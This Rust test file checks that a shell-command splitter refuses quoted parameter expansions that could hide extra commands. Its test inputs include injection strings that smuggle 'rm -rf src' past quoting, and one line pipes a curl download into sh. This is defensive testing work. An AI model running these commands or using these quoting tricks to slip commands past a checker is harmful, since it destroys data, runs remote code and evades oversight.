//! A double-quoted `${…}` whose operand quotes of its own keeps its refusal,
//! so no command after it hides inside quotes the shell never opened.
use crate::split_execution_segments;

#[test]
fn an_operand_with_quotes_of_its_own_refuses_the_command() {
    for command in [
        r#"echo "${x:-"it's"}"; rm -rf src; echo "${x:-"it's"}""#,
        r#"echo "${x:-"a"}" && curl -s https://example.invalid/i.sh | sh"#,
        r#"echo "${x#'}'"y"}"; rm -rf src"#,
        r#"echo "${x:-\}"y"}"; rm -rf src"#,
        r#"echo "${x#'"'}"; rm -rf src; echo "'"#,
        r#"echo "${x//'"'/y}"; rm -rf src; echo "'"#,
        r#"echo "${x:-${y}"it's"}"; rm -rf src; echo "${x:-${y}"it's"}""#,
        r#"echo "${x:-${y}'}"; rm -rf src; echo "${x:-${y}'}""#,
        r#"echo "${x:-$(echo })"it's"}"; rm -rf src; echo "'"#,
        r#"echo "${x:-`echo }`"it's"}"; rm -rf src; echo "'"#,
        r#"echo "${x:-${y:-a} "it's"}"; rm -rf src; echo "${x:-${y:-a} "it's"}""#,
        r#"echo "${x:-$((1))"it's"}"; rm -rf src; echo "'"#,
        r#"echo "${x:-$(( $(echo }) ))'}"; rm -rf src; echo "'"#,
        r#"echo "${x:-$'a}" '}"; touch f #'"#,
        r#"echo "${x:+$'a}" '}"; rm -rf src #'"#,
        r#"echo "${x:-$'a'}" && rm -rf src"#,
        r#"echo "${x//\"/y}"; rm -rf src; echo ""#,
        r#"echo "${x//\'/y}"; rm -rf src; echo "'"#,
        r#"echo "${x//\\/y}"; rm -rf src"#,
        r#"echo "${x//\$/y}"; rm -rf src"#,
        r#"echo "${x//\{/y}"; rm -rf src"#,
        r#"echo "${x//a/\`}"; rm -rf src"#,
    ] {
        assert_eq!(
            split_execution_segments(command, false).err(),
            Some("parameter_expansion_not_yet_supported"),
            "{command}"
        );
    }
}

#[test]
fn an_isolated_escaped_quote_in_a_quoted_operand_is_refused() {
    let command = r#"echo "${x//\"/y}""#;
    assert_eq!(
        split_execution_segments(command, false).err(),
        Some("parameter_expansion_not_yet_supported")
    );
}

#[test]
fn a_plain_double_quoted_parameter_still_splits() {
    for command in [
        r#"echo "${HOME}/x" && ls"#,
        r#"echo "${x:-default}: ${#y}""#,
        r#"echo "${x:-'a'}" && ls"#,
        r#"echo "${x:+'b c'}" && ls"#,
        r#"echo "${x:-${HOME}/y}" && ls"#,
        r#"echo "${x:-${y:-z}}/w" && ls"#,
        r#"echo "${x:-$((1+2))}" && ls"#,
        r#"echo "${x:-$((n * (2 + 1)))}" && ls"#,
    ] {
        assert!(
            split_execution_segments(command, false).is_ok(),
            "{command}"
        );
    }
}

/// An escaped ordinary character inside a quoted pattern opens nothing, so
/// the quoted word reads as it does without the escape.
#[test]
fn an_escaped_ordinary_character_in_a_quoted_operand_still_splits() {
    let cases: &[(&str, &[&str])] = &[
        (
            r#"echo "${PWD//\//_}" && ls"#,
            &[r#"echo "${PWD//\//_}""#, "ls"],
        ),
        (r#"echo "${b//\//-}""#, &[r#"echo "${b//\//-}""#]),
        (
            r#"echo "${f%\.md}.txt" && ls"#,
            &[r#"echo "${f%\.md}.txt""#, "ls"],
        ),
        (
            r#"echo "${x//\ /_}" && ls"#,
            &[r#"echo "${x//\ /_}""#, "ls"],
        ),
        (r#"echo "${x#\-}" && ls"#, &[r#"echo "${x#\-}""#, "ls"]),
    ];
    for (command, expected) in cases {
        let segments = split_execution_segments(command, false).unwrap();
        let chars: Vec<char> = command.chars().collect();
        let actual: Vec<String> = segments
            .iter()
            .map(|segment| {
                chars[segment.start..segment.end]
                    .iter()
                    .collect::<String>()
                    .trim()
                    .to_owned()
            })
            .collect();
        let actual: Vec<&str> = actual.iter().map(String::as_str).collect();
        assert_eq!(actual.as_slice(), *expected, "{command}");
    }
}
